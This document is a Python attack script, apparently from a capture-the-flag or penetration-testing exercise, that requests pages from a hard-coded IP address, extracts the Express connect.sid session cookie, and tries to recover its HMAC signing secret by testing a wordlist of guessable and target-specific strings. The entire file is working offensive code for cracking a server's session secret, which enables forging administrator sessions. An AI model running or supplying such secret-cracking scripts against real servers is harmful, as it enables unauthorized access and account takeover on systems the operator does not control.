import hmac, hashlib, base64, urllib.request, json, sys

B = 'http://89.108.127.99:15248'
sid = None
for path in ('/', '/admin/login'):
    r = urllib.request.Request(B + path)
    with urllib.request.urlopen(r, timeout=15) as resp:
        for k, v in resp.headers.items():
            if k.lower() == 'set-cookie':
                print('SET-COOKIE:', v[:120])
                if 'connect.sid=' in v:
                    sid = v.split('connect.sid=')[1].split(';')[0]
print('sid:', sid)
if not sid:
    sys.exit(0)
raw = urllib.parse.unquote(sid) if False else __import__('urllib.parse', fromlist=['unquote']).unquote(sid)
if raw.startswith('s:'):
    val, sig = raw[2:].rsplit('.', 1)
else:
    val, sig = raw, ''
secrets = ['secret', 'keyboard cat', 'asterion', 'asterion-secret', 'clearing', 'operator', 'admin',
           'password', 'changeme', 'session-secret', 'asterion-clearing', 'LC-2026-1007', 's3cr3t',
           'express', 'node', 'default', 'test', 'dev', 'production', 'supersecret', 'secretkey',
           'asterion_secret', 'review', 'operator-secret', 'rest', 'break', 'otdyh']
for s in secrets:
    mac = base64.b64encode(hmac.new(s.encode(), val.encode(), hashlib.sha256).digest()).decode().rstrip('=')
    if mac == sig:
        print('SECRET FOUND:', s)
        break
else:
    print('no secret matched; sig=', sig[:20], 'val=', val[:40])
